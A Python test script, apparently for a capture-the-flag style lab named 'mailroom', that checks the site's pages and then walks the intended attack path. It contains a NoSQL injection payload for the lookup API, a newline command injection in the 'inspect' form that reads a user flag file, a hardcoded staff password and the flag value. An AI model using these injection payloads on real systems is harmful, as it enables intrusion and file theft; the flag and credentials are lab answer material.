import os
import sys
import urllib.request
import urllib.parse
import http.cookiejar
import json

BASE_URL = os.environ.get("MAILROOM_URL", "http://127.0.0.1:8080")


def request(path, host=None, data=None, headers=None, opener=None):
    url = f"{BASE_URL}{path}"
    hdrs = dict(headers or {})
    if host:
        hdrs["Host"] = host
    body = None
    if data is not None:
        if isinstance(data, dict):
            body = urllib.parse.urlencode(data).encode("utf-8")
        elif isinstance(data, str):
            body = data.encode("utf-8")
        else:
            body = data
    req = urllib.request.Request(url, data=body, headers=hdrs)
    if opener:
        return opener.open(req, timeout=10)
    return urllib.request.urlopen(req, timeout=10)


def main():
    # 1. Public site health & pages
    for path in ["/health", "/", "/services", "/about", "/status", "/contact"]:
        with request(path) as resp:
            assert resp.status == 200, f"Expected 200 for {path}, got {resp.status}"
    print("[PASS] Public site pages and healthcheck")

    # 2. Git portal
    with request("/", host="git.mailroom.htb") as resp:
        assert resp.status == 200
        assert b"mailroom/staff-portal" in resp.read()
    with request("/mailroom/staff-portal", host="git.mailroom.htb") as resp:
        assert resp.status == 200
        assert b"/api/lookup" in resp.read()
    print("[PASS] Git portal repositories")

    # 3. Staff portal lookup & login
    payload = json.dumps({"email": "tristan@mailroom.htb", "password": {"$ne": ""}}).encode("utf-8")
    with request("/api/lookup", host="staff.mailroom.htb", data=payload, headers={"Content-Type": "application/json"}) as resp:
        assert resp.status == 200
        info = json.loads(resp.read().decode("utf-8"))
        assert info.get("found") is True and info.get("username") == "tristan"
    print("[PASS] Staff portal lookup")

    # 4. Staff login & inspect
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    with request("/login", host="staff.mailroom.htb", data={"email": "matthew@mailroom.htb", "password": "MatthewRelay#9941"}, opener=opener) as resp:
        assert resp.status == 200
        assert b"Staff Dashboard" in resp.read()

    with request("/inspect", host="staff.mailroom.htb", data={"host": "127.0.0.1\ncat$IFS/home/matthew/user.txt"}, opener=opener) as resp:
        assert resp.status == 200
        body = resp.read().decode("utf-8")
        assert "flag{mailroom_user_matthew_8f3a1c2d}" in body
    print("[PASS] Staff inspect & user flag verified")


if __name__ == "__main__":
    main()
